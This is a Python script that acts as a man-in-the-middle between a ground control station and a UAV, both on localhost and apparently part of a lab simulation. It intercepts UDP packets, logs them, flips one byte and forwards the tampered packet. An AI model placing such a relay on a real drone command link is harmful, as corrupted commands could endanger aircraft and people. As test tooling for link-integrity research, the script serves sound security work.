# attacker_mitm.py
import socket, time, os

LISTEN_ADDR = ('127.0.0.1', 9000)   # attacker listens here (GCS -> attacker)
REAL_UAV_ADDR = ('127.0.0.1', 8003) # where attacker forwards (the real UAV)
LOGDIR = "logs/mitm"
os.makedirs(LOGDIR, exist_ok=True)

print(f"[MITM] Listening on {LISTEN_ADDR} and forwarding (tampered) to {REAL_UAV_ADDR}")

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.bind(LISTEN_ADDR)

while True:
    data, addr = sock.recvfrom(65535)
    print(f"[MITM] Received {len(data)} bytes from {addr}")

    # Save original packet for analysis
    t = int(time.time())
    orig_path = f"{LOGDIR}/m2_orig_{t}.bin"
    with open(orig_path, "wb") as f:
        f.write(data)
    print(f"[MITM] Saved original packet to {orig_path}")

    # Tamper: flip a byte in the middle if packet is long enough
    b = bytearray(data)
    if len(b) > 10:
        idx = len(b)//2
        old = b[idx]
        b[idx] = old ^ 0xFF  # flip bits
        print(f"[MITM] Flipped byte index {idx} (0x{old:02x} -> 0x{b[idx]:02x})")
    else:
        # if too short, flip first byte (still a tamper)
        old = b[0]
        b[0] = old ^ 0xFF
        print(f"[MITM] Packet short — flipped byte 0 (0x{old:02x} -> 0x{b[0]:02x})")

    mod_path = f"{LOGDIR}/m2_mod_{t}.bin"
    with open(mod_path, "wb") as f:
        f.write(b)
    print(f"[MITM] Saved modified packet to {mod_path}")

    # Forward the modified packet to the real UAV
    s2 = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s2.sendto(bytes(b), REAL_UAV_ADDR)
    s2.close()
    print(f"[MITM] Forwarded modified packet to {REAL_UAV_ADDR}\n")
